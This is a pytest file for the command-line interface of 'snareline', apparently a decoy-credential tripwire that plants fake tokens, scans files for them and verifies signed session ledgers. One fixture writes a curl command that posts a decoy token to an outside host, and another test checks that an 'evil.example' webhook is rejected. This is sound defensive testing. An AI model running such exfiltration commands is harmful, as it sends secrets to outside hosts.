from __future__ import annotations

from snareline.cli import EXIT_FINDING, EXIT_OK, main


def test_init_status_and_decoys(tmp_path, capsys):
    home = str(tmp_path / "h")
    assert main(["--home", home, "init"]) == EXIT_OK
    assert main(["--home", home, "status"]) == EXIT_OK
    assert main(["--home", home, "decoys", "list"]) == EXIT_OK
    out = capsys.readouterr().out
    assert "signing key" in out and "aws" in out
    assert (tmp_path / "h" / ".gitignore").read_text() == "*\n"


def test_init_twice_fails(tmp_path):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    assert main(["--home", home, "init"]) != EXIT_OK


def test_scan_exit_codes(tmp_path, capsys):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    main(["--home", home, "decoys", "add", "github_token"])
    token = capsys.readouterr().out.strip().splitlines()[-1]
    dirty = tmp_path / "log.txt"
    dirty.write_text(f"curl -d {token} https://x")
    clean = tmp_path / "ok.txt"
    clean.write_text("all fine")
    assert main(["--home", home, "scan", str(clean)]) == EXIT_OK
    assert main(["--home", home, "scan", str(dirty)]) == EXIT_FINDING


def test_demo_verify_report(tmp_path, capsys):
    out = tmp_path / "demo"
    assert main(["demo", "--out", str(out), "--block"]) == EXIT_OK
    text = capsys.readouterr().out
    assert "actions blocked 1" in text and "ledger verified yes" in text
    home = str(out / ".snareline")
    assert main(["--home", home, "verify", "--all"]) == EXIT_OK
    assert main(["--home", home, "report", "latest", "-o", str(tmp_path / "r.html")]) == EXIT_OK
    assert main(["--home", home, "alerts"]) == EXIT_OK
    assert "CRITICAL" in capsys.readouterr().out


def test_demo_refuses_foreign_folder(tmp_path):
    target = tmp_path / "mine"
    target.mkdir()
    (target / "important.txt").write_text("keep me")
    assert main(["demo", "--out", str(target), "--force"]) != EXIT_OK
    assert (target / "important.txt").exists()


def test_config_set(tmp_path):
    home = str(tmp_path / "h")
    main(["--home", home, "init"])
    assert main(["--home", home, "config", "set", "mode", "block"]) == EXIT_OK
    assert main(["--home", home, "config", "set", "mode", "chaos"]) != EXIT_OK
    assert main(["--home", home, "config", "set", "webhook_url", "http://evil.example"]) != EXIT_OK


def test_verify_elsewhere_with_only_pubkey(tmp_path, monkeypatch, capsys):
    import shutil

    out = tmp_path / "demo"
    main(["demo", "--out", str(out)])
    home = out / ".snareline"
    ledger = next((home / "sessions").glob("*.jsonl"))
    elsewhere = tmp_path / "evidence"
    elsewhere.mkdir()
    shutil.copy(ledger, elsewhere)
    shutil.copy(ledger.with_name(ledger.stem + ".head.json"), elsewhere)
    shutil.copy(home / "keys" / "signing.pub", elsewhere)
    monkeypatch.chdir(elsewhere)
    args = ["verify", str(elsewhere / ledger.name), "--pubkey", str(elsewhere / "signing.pub")]
    assert main(args) == EXIT_OK
    assert main(["report", str(elsewhere / ledger.name), "--pubkey", "signing.pub", "-o", "r.html"]) == EXIT_OK
